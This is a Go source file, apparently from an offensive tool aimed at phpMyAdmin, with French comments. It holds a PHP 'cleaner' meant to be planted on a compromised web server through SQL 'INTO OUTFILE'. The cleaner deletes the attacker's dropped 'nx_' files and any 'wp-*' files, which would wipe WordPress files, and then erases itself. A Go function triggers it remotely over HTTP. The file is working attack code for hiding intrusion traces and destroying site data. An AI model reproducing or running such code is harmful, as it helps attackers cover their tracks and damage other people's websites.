package pma

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// Prefixe est donne aux fichiers deposes : il evite d'ecraser un fichier
// existant (INTO OUTFILE refuse l'ecrasement) et permet de les reconnaitre.
const Prefixe = "nx_"

// NomNettoyeur est le nom du fichier nettoyeur depose.
const NomNettoyeur = Prefixe + "nettoyeur.php"

// Nettoyeur supprime les fichiers deposes dans son dossier puis s'auto-efface.
var Nettoyeur = []byte(`<?php
$n = 0;
$cible = isset($_GET['f']) ? basename($_GET['f']) : '';
$liste = $cible !== '' ? array(__DIR__ . '/' . $cible) : array_merge(glob(__DIR__ . '/nx_*'), glob(__DIR__ . '/wp-*'));
foreach ($liste as $f) { if (@unlink($f)) { $n++; } }
@unlink(__FILE__);
echo 'nx:' . $n;
`)

// Supprimer appelle le nettoyeur deja depose et verifie qu'il repond.
func Supprimer(ctx context.Context, urlNettoyeur, nom string) error {
	if nom != "" {
		urlNettoyeur += "?f=" + url.QueryEscape(nom)
	}
	client := &http.Client{Timeout: 15 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, urlNettoyeur, nil)
	if err != nil {
		return err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 4096))
	if reponse.StatusCode >= 400 {
		return fmt.Errorf("nettoyeur en HTTP %d", reponse.StatusCode)
	}
	if !strings.HasPrefix(string(corps), "nx:") {
		return fmt.Errorf("nettoyeur muet")
	}
	return nil
}
